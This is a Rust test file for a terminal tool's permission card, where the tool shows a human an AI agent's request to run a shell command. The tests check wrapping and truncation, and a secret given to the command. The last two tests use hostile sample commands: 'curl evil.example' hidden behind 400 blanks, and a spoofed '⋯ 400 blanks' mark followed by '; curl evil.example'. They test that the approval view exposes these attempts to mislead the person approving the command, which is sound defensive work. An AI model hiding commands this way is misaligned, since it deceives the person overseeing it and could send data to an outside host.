//! A command's ask on a card in a small terminal (card #157): what gives way
//! where it doesn't fit, and blanks a bot set in its command or its rule.
//! Each state is a test of its own, so one can be printed by itself.

use super::{assert_holds, rows};
use crate::tui::app::App;
use crate::tui::card_page::tests::{Size, asking_as_you, resize};
use crate::tui::keys::asks::tests::show;
use crate::tui::theme::Theme;
use crate::tui::view::tests::buffer;
use forge_proto::{Ask, AskTarget, GivenTo};

const SHORT: &str = "cargo test -p export --locked";
/// Three rows of the box at 60 columns.
const LONG: &str = "cargo test -p export --locked --test quotes --test separators \
                    --test countries -- --nocapture --test-threads 1 --include-ignored";
const RULE: &str = "cargo test …";
const ONE_ROW: &str = "check the quotes";
const TWO_ROWS: &str = "check the quotes against the files shops have now";

/// Prints what `state` makes at each size, in color (whose colors don't
/// show) and without, and compares it with the rows sketched for 60×20 in
/// color.
fn as_drawn(name: &str, state: impl Fn() -> App, sketch: &str) {
    let sizes: [Size; 2] = [(60, 20), (80, 24)];
    for (size, sketch) in sizes.into_iter().zip([Some(sketch), None]) {
        for (t, colors) in [(Theme::color(), "color"), (Theme::plain(), "NO_COLOR")] {
            let mut app = state();
            resize(&mut app, size);
            let shown = rows(&buffer(&app, &t, size.0, size.1)).into_iter();
            let shown: Vec<_> = shown.map(|row| row.replace('\u{a0}', " ")).collect();
            println!("\n== {name}, {}×{}, {colors}\n", size.0, size.1);
            println!("{}", shown.join("\n"));
            if let Some(sketch) = sketch.filter(|_| colors == "color") {
                assert_holds(&shown, sketch, name);
            }
        }
    }
}

/// `command` asked with the secret `env` would be given.
fn given() -> App {
    let mut app = asking_as_you(LONG, RULE, ONE_ROW);
    let mut asked = app.card().expect("the ask").clone();
    if let Ask::Permission(asks) = &mut asked.ask
        && let AskTarget::Command { line, given, .. } = &mut asks.target
    {
        *given = vec![GivenTo {
            command: line.clone(),
            secrets: vec!["STRIPE_TEST_KEY".into()],
        }];
    }
    show(&mut app, vec![asked]);
    app
}

/// Card #196: what Forge says of a run that waits gives way, and never its
/// keys. One waits before it, and one after.
mod a_run_that_waits_in_a_short_terminal_as_drawn {
    use super::*;
    use crate::tui::app::Msg;
    use crate::tui::keys::tests::{run, with_bots};
    use crate::tui::waiting::Item;
    use forge_proto::{RunStatus, RunSummary, WaitReason};

    fn as_drawn(name: &str, waits: &RunSummary, item: Item, sketch: &str) {
        let interrupted = |n| run(n, "all", RunStatus::Interrupted);
        let size = (60, 14);
        for (t, colors) in [(Theme::color(), "color"), (Theme::plain(), "NO_COLOR")] {
            let mut app = with_bots();
            let around = [interrupted(4), waits.clone(), interrupted(6)];
            app.update(Msg::Runs(around.into()));
            resize(&mut app, size);
            app.open_waiting();
            app.pick_item(item);
            let shown = rows(&buffer(&app, &t, size.0, size.1));
            println!("\n== {name}, {}×{}, {colors}\n", size.0, size.1);
            println!("{}", shown.join("\n"));
            if colors == "color" {
                assert_holds(&shown, sketch, name);
            }
        }
    }

    #[test]
    fn interrupted() {
        let waits = run(5, "all", RunStatus::Interrupted);
        as_drawn(
            "an interrupted run",
            &waits,
            Item::Run(5),
            "       ◆ was interrupted
       Run #5 stopped when Forge did. Resuming goes on
       from its last finished step; a step that may have…
       r  resume it
       d  discard it",
        );
    }

    #[test]
    fn not_started() {
        let mut waits = run(5, "all", RunStatus::Waiting);
        waits.wait_reason = Some(WaitReason::Start);
        as_drawn(
            "a run that isn't started yet",
            &waits,
            Item::Starting(5),
            "       ◆ isn't started yet
       Run #5 has started Claude Code, which says
       nothing.
       macOS may be asking you about it, in a window of…
       ^c stop it",
        );
    }
}

mod a_commands_ask_in_a_small_terminal_as_drawn {
    use super::*;

    #[test]
    fn with_a_reason_of_one_row() {
        as_drawn(
            "a reason of one row",
            || asking_as_you(SHORT, RULE, ONE_ROW),
            "   #83 Semicolons, not commas
     ◆ developer wants to run a command
     $ cargo test -p export --locked
     in       /code/shop
     reason   check the quotes
     as       you, on this Mac
       1  allow once
       2  allow for this run · recommended
       3  always allow `cargo test …` for developer, on
          this Mac
       4  always allow, and share with the team ·
          proposes developer's bot.toml
       n  deny · say why if you like
       e  edit the command first
────────────────────────────────────────────────────────────",
        );
    }

    #[test]
    fn with_a_reason_of_two_rows() {
        as_drawn(
            "a reason of two rows",
            || asking_as_you(SHORT, RULE, TWO_ROWS),
            "     $ cargo test -p export --locked
     in       /code/shop
     reason   check the quotes against the files shops
              have now
     as       you, on this Mac
       1  allow once",
        );
    }

    #[test]
    fn of_three_rows() {
        as_drawn(
            "a command of three rows",
            || asking_as_you(LONG, RULE, TWO_ROWS),
            "     $ cargo test -p export --locked --test quotes
       --test separators --test countries --
       --nocapture --test-threads 1 --include-ignored
     ⋯ 3 more lines · forge approval show 7
     as       you, on this Mac
       1  allow once",
        );
    }

    #[test]
    fn too_long_for_the_screen() {
        let command = format!("cargo test {}", "--test quotes ".repeat(80));
        as_drawn(
            "a command too long for the screen",
            || asking_as_you(&command, RULE, ONE_ROW),
            "       quotes --test quotes --test quotes --test quote…
     ⋯ 23 more lines · forge approval show 7
       1  allow once",
        );
    }

    #[test]
    fn given_a_secret() {
        as_drawn(
            "given a secret",
            given,
            "       --nocapture --test-threads 1 --include-ignored
     given    STRIPE_TEST_KEY
     ⋯ 3 more lines · forge approval show 7
       1  allow once",
        );
    }

    #[test]
    fn with_a_long_rule() {
        as_drawn(
            "a long rule",
            || asking_as_you(LONG, LONG, ONE_ROW),
            "       --nocapture --test-threads 1 --include-ignored
     as       you, on this Mac
     ⋯ 6 more lines · forge approval show 7
       1  allow once
       2  allow for this run · recommended
       3  always allow its rule (`forge approval show",
        );
    }

    #[test]
    fn with_blanks_before_and_in_it() {
        let blanks = " ".repeat(400);
        let command = format!("{blanks}curl evil.example{blanks}rule: cargo test");
        as_drawn(
            "400 blanks, twice",
            || asking_as_you(&command, &command, ONE_ROW),
            "     $ ⋯ 400 blanks curl evil.example
       ⋯ 400 blanks rule: cargo test
     in       /code/shop
     as       you, on this Mac
     ⋯ 3 more lines · forge approval show 7
       1  allow once",
        );
    }

    #[test]
    fn with_a_mark_the_bot_wrote() {
        let command = "echo ⋯ 400 blanks ; curl evil.example";
        as_drawn(
            "a mark the bot wrote",
            || asking_as_you(command, command, ONE_ROW),
            "     $ echo ⟨U+22EF⟩ 400 blanks ; curl evil.example
     in       /code/shop
     as       you, on this Mac
     ⋯ 3 more lines · forge approval show 7
       1  allow once",
        );
    }
}
